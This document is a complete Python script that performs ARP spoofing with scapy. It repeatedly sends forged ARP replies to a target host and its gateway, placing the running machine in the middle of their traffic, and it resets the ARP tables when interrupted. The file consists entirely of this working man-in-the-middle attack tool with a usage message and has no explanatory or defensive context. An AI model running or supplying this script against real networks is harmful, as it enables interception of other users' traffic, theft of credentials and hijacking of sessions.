#!/usr/bin/env python3

import scapy.all as scapy
import sys
import time

def get_mac(ip):
    arp_request = scapy.ARP(pdst=ip)
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast/arp_request

    answered = scapy.srp(arp_request_broadcast, timeout=1, verbose=False)[0]

    return answered[0][1].hwsrc

def spoof(target_ip, spoof_ip):
    target_mac = get_mac(target_ip)
    packet = (scapy.Ether(dst=target_mac)/scapy.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip))
    scapy.sendp(packet, verbose=False)

def restore(dest_ip, source_id):
    dest_mac = get_mac(dest_ip)
    source_mac = get_mac(source_id)
    packet = (scapy.Ether(dst=dest_mac)/scapy.ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_id, hwsrc=source_mac))
    scapy.sendp(packet, verbose=False)

def get_args():
    if len(sys.argv) != 3:
        sys.exit(f'[!] Usage: {sys.argv[0]} target_ip gateway_ip')
    
    return sys.argv[1:]
    
if __name__ == "__main__":
    sent_count = 0
    target, gateway = sys.argv[1:]
    print(f'[?] Target IP:    {target}')
    print(f'[?] Gateway IP:   {gateway}')
    
    try:
        while True:
            spoof(target, gateway)
            spoof(gateway, target)
            sent_count += 2
            print(f'\r[+] Packets sent: {sent_count}', end='')
            time.sleep(2)
    except KeyboardInterrupt:
        restore(target, gateway)
        restore(gateway, target)
        sys.exit('\n[!] Keyboard Interrupt Detected... Exiting...')
